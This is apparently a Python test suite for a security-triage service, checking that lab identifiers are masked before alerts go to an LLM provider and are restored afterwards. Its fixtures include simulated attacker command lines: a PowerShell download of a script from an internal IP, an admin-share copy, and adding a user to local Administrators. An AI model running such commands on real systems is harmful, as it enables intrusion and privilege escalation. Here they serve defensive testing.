"""Week 8 day 1: lab identifiers are masked before any request reaches a provider.

Acceptance (docs/ke-hoach-tuan-8.md, section 1.3 and 3):
- no original value appears in the request sent to the provider;
- evidence that is valid on the redacted copy is still accepted.

All names below are fictitious. Splunk and the provider are offline fakes.
"""

import json
import os
from pathlib import Path
import sys
import tempfile
import unittest
from unittest.mock import patch

import httpx2
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "ai-service"))
try:
    import redaction
    from llm_client import DEEPSEEK_URL
    from main import app
    from schemas import TriageInput
    from splunk_context import ContextRow, EnrichmentResult
finally:
    sys.path.pop(0)

REAL_CLIENT = httpx2.Client
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
HOST = "WKS-HANOI-07"
OTHER_HOST = "FS-HAIPHONG-02"
DOMAIN = "ACME"
USER = "tran.binh"
USER2 = "le.chi"
SID = "S-1-5-21-1111111111-2222222222-3333333333-1104"
IP = "10.20.30.40"
IP6 = "fd00:1234:5678::42"

PAYLOAD = {"result": {
    "_time": "1800000000",
    "host": HOST,
    "User": f"SID:{SID}",
    "Image": "powershell.exe (Event 4104)",
    "CommandLine": (
        f"iwr http://{IP}/a.ps1 -OutFile C:\\Users\\{USER}\\AppData\\Local\\Temp\\a.ps1;"
        f" Copy-Item \\\\{HOST}\\c$\\Users\\{USER}\\x.txt C:\\Users\\Public\\x.txt"
    ),
    "ParentImage": "N/A",
    "ParentCommandLine": "N/A",
    "EventCode": "4104",
    "rule_id": "PS-001",
    "event_key": "v1:" + "ab" * 32,
    "ScriptBlockId": "0f8c1e2a-3b4d-4c5e-8f6a-7b8c9d0e1f2a",
}}
SPLUNK_REPLY = {"results": [
    {"soc_epoch": "1799999999.800", "_cd": "16:1", "index": "windows_sysmon", "EventCode": "1",
     "soc_rel": "process", "Image": PS,
     "CommandLine": f"powershell.exe -File C:\\Users\\{USER}\\Desktop\\run.ps1 -Target {DOMAIN}\\{USER2}",
     "ParentImage": "C:\\Windows\\explorer.exe", "ParentCommandLine": "C:\\Windows\\Explorer.EXE",
     "User": f"{DOMAIN}\\{USER}", "IntegrityLevel": "High"},
    {"soc_epoch": "1800000000.100", "_cd": "16:2", "index": "windows_sysmon", "EventCode": "3",
     "soc_rel": "process_io", "Image": PS, "DestinationIp": IP6, "DestinationPort": "445",
     "Protocol": "tcp"},
    {"soc_epoch": "1800000000.400", "_cd": "16:3", "index": "windows_sysmon", "EventCode": "1",
     "soc_rel": "child_process", "Image": "C:\\Windows\\System32\\net.exe",
     "CommandLine": f"net localgroup Administrators {DOMAIN}\\{USER2} /add & ping 127.0.0.1 & dir \\\\{OTHER_HOST}\\share",
     "ParentImage": PS, "ParentCommandLine": f"powershell.exe -File C:\\Users\\{USER}\\Desktop\\run.ps1",
     "User": "NT AUTHORITY\\SYSTEM", "IntegrityLevel": "System"},
]}
ORIGINALS = (HOST, DOMAIN, USER, USER2, SID, "1111111111", IP, IP6)

ENV = {
    "LLM_PROVIDER": "deepseek", "LLM_MODEL": "deepseek-flash", "LLM_API_KEY": "",
    "DEEPSEEK_API_KEY": "sk-unit-test", "LLM_MAX_TOKENS": "2000", "LLM_TEMPERATURE": "",
    "LLM_REASONING_EFFORT": "", "LLM_REDACT": "", "LLM_REDACT_NAMES_FILE": "",
    "LLM_REDACT_MAP_FILE": "",
    "ENRICHMENT_ENABLED": "true", "SPLUNK_REST_URL": "https://splunk.test:8089",
    "SPLUNK_TRIAGE_USERNAME": "reader", "SPLUNK_TRIAGE_PASSWORD": "secret", "SPLUNK_CA_FILE": "",
    "ENRICHMENT_INDEXES": "windows_sysmon,windows_powershell",
}


def reply(output: dict) -> httpx2.Response:
    return httpx2.Response(200, json={"model": "deepseek-flash", "choices": [
        {"finish_reason": "stop", "message": {"content": json.dumps(output)}}]},
        request=httpx2.Request("POST", DEEPSEEK_URL))


def output(evidence, summary="Review.", next_steps=("Verify.",)):
    return {"severity": "medium", "verdict": "needs_context", "summary": summary,
            "evidence": evidence, "next_steps": list(next_steps)}


class FakeProvider:
    """Records each request body; answers with whatever `answer(user_data)` returns."""

    def __init__(self, answer=None):
        self.bodies = []
        self.answer = answer or (lambda data: output([{"field": "EventCode", "value": "4104"}]))

    def __call__(self, url, **kwargs):
        self.bodies.append(kwargs["json"])
        return reply(self.answer(self.user_data()))

    def user_data(self, n=-1):
        return json.loads(self.bodies[n]["messages"][1]["content"])

    def wire(self, n=-1):
        """The request body as it goes on the wire, and with JSON escapes undone."""
        body = self.bodies[n]
        return json.dumps(body), json.dumps(body, ensure_ascii=False).replace("\\\\", "\\")


class RedactionApiTest(unittest.TestCase):
    env: dict = {}
    splunk_reply = SPLUNK_REPLY

    def setUp(self):
        self.enterContext(patch.dict(os.environ, {**ENV, **self.env}))
        # Never pick up the developer's .local/redact-names.json: CI has none.
        self.enterContext(patch.object(redaction, "DEFAULT_NAMES_FILE", ROOT / ".local" / "no-such-names.json"))
        reply_body = self.splunk_reply
        self.enterContext(patch("splunk_context.httpx2.Client", side_effect=lambda **_: REAL_CLIENT(
            transport=httpx2.MockTransport(lambda request: httpx2.Response(200, json=reply_body)))))
        self.provider = FakeProvider()
        self.transport = self.enterContext(patch("llm_client.httpx2.post", side_effect=self.provider))
        self.client = self.enterContext(TestClient(app))
        self.payload = json.loads(json.dumps(PAYLOAD))

    def post(self):
        return self.client.post("/triage", params={"mode": "llm"}, json=self.payload)

    def assert_no_originals(self, *extra):
        for text in self.provider.wire():
            for value in ORIGINALS + extra:
                self.assertNotIn(value.casefold(), text.casefold(), value)


class RequestContentTests(RedactionApiTest):
    def test_no_original_value_reaches_the_provider(self):
        self.assertEqual(self.post().status_code, 200)
        self.assertEqual(self.transport.call_count, 1)
        self.assert_no_originals()
        data = self.provider.user_data()
        self.assertEqual(data["enrichment"]["status"], "ok")
        self.assertEqual(len(data["enrichment"]["rows"]), 3)

    def test_tokens_replace_each_kind_of_identifier(self):
        self.post()
        context = self.provider.user_data()["context"]
        rows = [r["fields"] for r in self.provider.user_data()["enrichment"]["rows"]]
        self.assertEqual(context["host"], "HOST-1")
        self.assertEqual(context["User"], "SID:SID-1")
        # Structured fields are numbered first: the row's DestinationIp is IP-1, the
        # address that appears only inside CommandLine is IP-2.
        self.assertEqual(context["CommandLine"], (
            "iwr http://IP-2/a.ps1 -OutFile C:\\Users\\USER-1\\AppData\\Local\\Temp\\a.ps1;"
            " Copy-Item \\\\HOST-1\\c$\\Users\\USER-1\\x.txt C:\\Users\\Public\\x.txt"))
        self.assertEqual(rows[0]["User"], "USER-1")
        self.assertEqual(rows[0]["CommandLine"],
                         "powershell.exe -File C:\\Users\\USER-1\\Desktop\\run.ps1 -Target USER-2")
        self.assertEqual(rows[1]["DestinationIp"], "IP-1")

    def test_same_value_gets_the_same_token_in_payload_and_rows(self):
        self.post()
        data = self.provider.user_data()
        rows = data["enrichment"]["rows"]
        # tran.binh: profile path in the payload, ACME\tran.binh as the row's User.
        self.assertIn("C:\\Users\\USER-1\\", data["context"]["CommandLine"])
        self.assertEqual(rows[0]["fields"]["User"], "USER-1")
        self.assertIn("C:\\Users\\USER-1\\", rows[2]["fields"]["ParentCommandLine"])

    def test_builtin_principals_loopback_and_public_profile_stay_readable(self):
        self.post()
        data = self.provider.user_data()
        child = data["enrichment"]["rows"][2]["fields"]
        self.assertEqual(child["User"], "NT AUTHORITY\\SYSTEM")
        self.assertIn("net localgroup Administrators USER-2 /add", child["CommandLine"])
        self.assertIn("ping 127.0.0.1", child["CommandLine"])
        self.assertIn("C:\\Users\\Public\\x.txt", data["context"]["CommandLine"])
        self.assertEqual(data["enrichment"]["rows"][0]["fields"]["Image"], PS)

    def test_redaction_is_forced_for_a_real_provider_even_when_switched_off(self):
        with patch.dict(os.environ, {"LLM_REDACT": "false"}):
            self.assertEqual(self.post().status_code, 200)
        self.assert_no_originals()

    def test_redaction_also_applies_without_enrichment(self):
        with patch.dict(os.environ, {"ENRICHMENT_ENABLED": "false"}):
            self.assertEqual(self.post().status_code, 200)
        self.assertEqual(self.provider.user_data()["enrichment"], {"status": "disabled"})
        self.assert_no_originals()

    def test_host_only_named_inside_a_command_line_needs_the_names_file(self):
        self.post()
        self.assertIn(OTHER_HOST, self.provider.wire()[0])  # no structured field names it
        with tempfile.TemporaryDirectory() as tmp:
            names = Path(tmp) / "names.json"
            names.write_text(json.dumps({"hosts": [OTHER_HOST]}), encoding="utf-8")
            with patch.dict(os.environ, {"LLM_REDACT_NAMES_FILE": str(names)}):
                self.assertEqual(self.post().status_code, 200)
        self.assert_no_originals(OTHER_HOST)


class EvidenceTests(RedactionApiTest):
    def test_evidence_valid_on_the_redacted_copy_is_accepted_and_restored(self):
        def answer(data):
            row = data["enrichment"]["rows"][0]
            return output(
                [{"field": "host", "value": data["context"]["host"]},
                 {"field": "CommandLine", "value": data["context"]["CommandLine"]},
                 {"field": "User", "value": row["fields"]["User"], "source": "enrichment", "ref": row["id"]}],
                summary="PowerShell on HOST-1 run by USER-1 fetched a script from IP-2.",
                next_steps=["Ask USER-1 about C:\\Users\\USER-1\\Desktop\\run.ps1."],
            )
        self.provider.answer = answer
        response = self.post()
        self.assertEqual(response.status_code, 200, response.text)
        report = response.json()
        self.assertEqual(report["evidence"], [
            {"field": "host", "value": HOST},
            {"field": "CommandLine", "value": PAYLOAD["result"]["CommandLine"]},
            {"field": "User", "value": f"{DOMAIN}\\{USER}", "source": "enrichment", "ref": "ctx-1"},
        ])
        self.assertEqual(report["summary"], f"PowerShell on {HOST} run by {USER} fetched a script from {IP}.")
        self.assertEqual(report["next_steps"], [f"Ask {USER} about C:\\Users\\{USER}\\Desktop\\run.ps1."])
        self.assertEqual(report["enrichment"]["status"], "ok")

    def test_evidence_quoting_a_value_the_model_never_saw_is_rejected(self):
        self.provider.answer = lambda data: output([{"field": "host", "value": HOST}])
        response = self.post()
        self.assertEqual(response.status_code, 502)
        self.assertEqual(response.json()["error"]["code"], "LLM_SCHEMA_MISMATCH")

    def test_row_evidence_with_the_original_value_is_rejected(self):
        self.provider.answer = lambda data: output(
            [{"field": "User", "value": f"{DOMAIN}\\{USER}", "source": "enrichment", "ref": "ctx-1"}])
        self.assertEqual(self.post().status_code, 502)

    def test_unknown_token_in_the_summary_is_left_as_is(self):
        self.provider.answer = lambda data: output([], summary="HOST-1 and HOST-99.")
        self.assertEqual(self.post().json()["summary"], f"{HOST} and HOST-99.")


class FailClosedTests(RedactionApiTest):
    def test_missing_names_file_named_explicitly_blocks_the_request(self):
        with patch.dict(os.environ, {"LLM_REDACT_NAMES_FILE": str(ROOT / ".local" / "no-such-file.json")}):
            response = self.post()
        self.assertEqual(response.status_code, 503)
        self.assertEqual(response.json()["error"]["code"], "LLM_UNAVAILABLE")
        self.transport.assert_not_called()

    def test_malformed_names_file_blocks_the_request(self):
        with tempfile.TemporaryDirectory() as tmp:
            names = Path(tmp) / "names.json"
            names.write_text(json.dumps({"hosts": "not-a-list"}), encoding="utf-8")
            with patch.dict(os.environ, {"LLM_REDACT_NAMES_FILE": str(names)}):
                self.assertEqual(self.post().status_code, 503)
        self.transport.assert_not_called()

    def test_mapping_file_outside_local_dir_blocks_the_request(self):
        with tempfile.TemporaryDirectory() as tmp:
            with patch.dict(os.environ, {"LLM_REDACT_MAP_FILE": str(Path(tmp) / "map.jsonl")}):
                self.assertEqual(self.post().status_code, 503)
        self.transport.assert_not_called()

    def test_mapping_file_inside_local_dir_records_tokens(self):
        with tempfile.TemporaryDirectory() as tmp:
            local = Path(tmp) / ".local"
            with patch.object(redaction, "LOCAL_DIR", local), \
                    patch.dict(os.environ, {"LLM_REDACT_MAP_FILE": str(local / "redaction" / "map.jsonl")}):
                self.assertEqual(self.post().status_code, 200)
            lines = (local / "redaction" / "map.jsonl").read_text(encoding="utf-8").splitlines()
        entry = json.loads(lines[0])
        self.assertEqual(entry["event_key"], PAYLOAD["result"]["event_key"])
        self.assertEqual(entry["map"]["HOST-1"], HOST)
        self.assertEqual(entry["map"]["USER-1"], USER)


class MockProviderTests(RedactionApiTest):
    env = {"LLM_PROVIDER": "mock"}

    def test_mock_without_flag_sees_original_values(self):
        with patch("llm_client.mock_llm_triage", wraps=__import__("llm_client").mock_llm_triage) as mock:
            self.assertEqual(self.post().status_code, 200)
        self.assertEqual(mock.call_args.args[0].context["host"], HOST)

    def test_mock_with_flag_sees_redacted_values_and_report_is_restored(self):
        with patch.dict(os.environ, {"LLM_REDACT": "true"}), \
                patch("llm_client.mock_llm_triage", wraps=__import__("llm_client").mock_llm_triage) as mock:
            response = self.post()
        self.assertEqual(response.status_code, 200)
        alert, enrichment = mock.call_args.args
        self.assertEqual(alert.context["host"], "HOST-1")
        self.assertEqual(enrichment.rows[0].fields["User"], "USER-1")
        # The mock cites ctx-1's Image; the analyst gets the real value back.
        self.assertIn({"field": "Image", "value": PS, "source": "enrichment", "ref": "ctx-1"},
                      response.json()["evidence"])
        self.transport.assert_not_called()


def alert_with(**context) -> TriageInput:
    return TriageInput(rule_id="PS-001", event_key="v1:test", context=context)


def rows(*fields) -> EnrichmentResult:
    return EnrichmentResult("ok", rows=[
        ContextRow(id=f"ctx-{n}", time="1800000000.000", event_code="1", relation="process", fields=f)
        for n, f in enumerate(fields, start=1)])


class JoinedNameTests(unittest.TestCase):
    """Names glued to other text with - or _ (task names, run tags, file names)."""

    def redacted(self, command: str):
        alert = TriageInput.from_webhook({"result": {
            "rule_id": "PS-001", "event_key": "v1:x", "EventCode": "1", "host": HOST,
            "User": f"{DOMAIN}\\{USER}", "CommandLine": command}})
        return alert, redaction.redact(alert, None)

    def test_names_joined_with_hyphen_or_underscore_are_masked_and_restored(self):
        for command in (
            f"OneDrive Update Task-{DOMAIN}\\{USER}", f"Task-{DOMAIN}", f"RUN-POSITIVE-{HOST}-20261122",
            f"dump_{HOST}.zip", f"{HOST}_backup", f"{USER}-profile", f"log_{USER}_1", f"x-{HOST}-y", f"key_{SID}",
        ):
            with self.subTest(command=command):
                _, result = self.redacted(command)
                sent = result.alert.context["CommandLine"]
                for original in (HOST, DOMAIN, USER, "1111111111"):
                    self.assertNotIn(original.casefold(), sent.casefold())
                restored = result.redactor.restore_text(sent).casefold()
                if "\\" not in command:  # DOMAIN\user collapses to the user token by design
                    self.assertEqual(restored, command.casefold())

    def test_a_name_inside_a_longer_word_is_left_alone(self):
        command = f"{DOMAIN}Log {HOST}2 x{USER}"
        self.assertEqual(self.redacted(command)[1].alert.context["CommandLine"], command)

    def test_token_like_text_after_a_hyphen_is_not_reused(self):
        _, result = self.redacted(f"RUN-HOST-4 on {HOST}")
        self.assertEqual(result.alert.context["host"], "HOST-5")


class RedactorUnitTests(unittest.TestCase):
    def test_value_cut_at_the_field_limit_does_not_leak_part_of_a_name(self):
        result = redaction.redact(alert_with(host=HOST), rows({"CommandLine": "dir \\\\WKS-HANO"}))
        self.assertEqual(result.enrichment.rows[0].fields["CommandLine"], "dir \\\\HOST-1")

    def test_cut_profile_folder_maps_to_the_known_user(self):
        result = redaction.redact(alert_with(User=f"{DOMAIN}\\{USER}"),
                                  rows({"CommandLine": "type C:\\Users\\tran.b"}))
        self.assertEqual(result.enrichment.rows[0].fields["CommandLine"], "type C:\\Users\\USER-1")

    def test_tokens_already_in_the_log_are_not_reused(self):
        result = redaction.redact(alert_with(host=HOST, CommandLine="echo HOST-1 USER-3"), None)
        self.assertEqual(result.alert.context["host"], "HOST-2")
        self.assertEqual(result.alert.context["CommandLine"], "echo HOST-1 USER-3")
        self.assertEqual(result.redactor.restore_text("HOST-1 HOST-2"), f"HOST-1 {HOST}")

    def test_machine_account_and_local_account_use_the_host_token(self):
        result = redaction.redact(
            alert_with(host=HOST, User=f"{HOST}\\{USER}", CommandLine=f"{DOMAIN}\\{OTHER_HOST}$"),
            rows({"User": f"{DOMAIN}\\{OTHER_HOST}$"}))
        self.assertEqual(result.alert.context["User"], "USER-1")
        self.assertEqual(result.enrichment.rows[0].fields["User"], "HOST-2$")
        self.assertEqual(result.alert.context["CommandLine"], "HOST-2$")
        self.assertEqual(result.mapping()["HOST-1"], HOST)

    def test_case_differences_share_one_token(self):
        result = redaction.redact(alert_with(host=HOST.lower(), CommandLine=f"ping {HOST}"), None)
        self.assertEqual(result.alert.context["CommandLine"], "ping HOST-1")

    def test_fqdn_short_name_and_ipv4_mapped_ipv6(self):
        result = redaction.redact(
            alert_with(host=f"{HOST}.acme.example", src_ip=f"::ffff:{IP}", CommandLine=f"ping {HOST}"), None)
        self.assertEqual(result.alert.context["CommandLine"], "ping HOST-2")
        self.assertNotIn(IP, json.dumps(result.alert.context))

    def test_missing_markers_and_non_strings_are_untouched(self):
        result = redaction.redact(alert_with(host="N/A", User=None, failed_events=12, signal=["a", HOST]), None)
        self.assertEqual(result.alert.context, {"host": "N/A", "User": None, "failed_events": 12,
                                                "signal": ["a", HOST]})
        self.assertEqual(result.alert.missing_context(), ("EventCode", "CommandLine"))

    def test_required_context_and_rule_survive_redaction(self):
        result = redaction.redact(alert_with(EventCode="4104", CommandLine=f"iwr http://{IP}/x"), None)
        self.assertTrue(result.alert.supports_rule())
        self.assertEqual(result.alert.missing_context(), ())
        self.assertEqual(result.alert.event_key, "v1:test")

    def test_redaction_required_only_skips_the_mock_without_flag(self):
        self.assertFalse(redaction.redaction_required("mock", {}))
        self.assertTrue(redaction.redaction_required("mock", {"LLM_REDACT": "true"}))
        for provider in ("deepseek", "gemini", "openai"):
            self.assertTrue(redaction.redaction_required(provider, {"LLM_REDACT": "false"}))


if __name__ == "__main__":
    unittest.main()
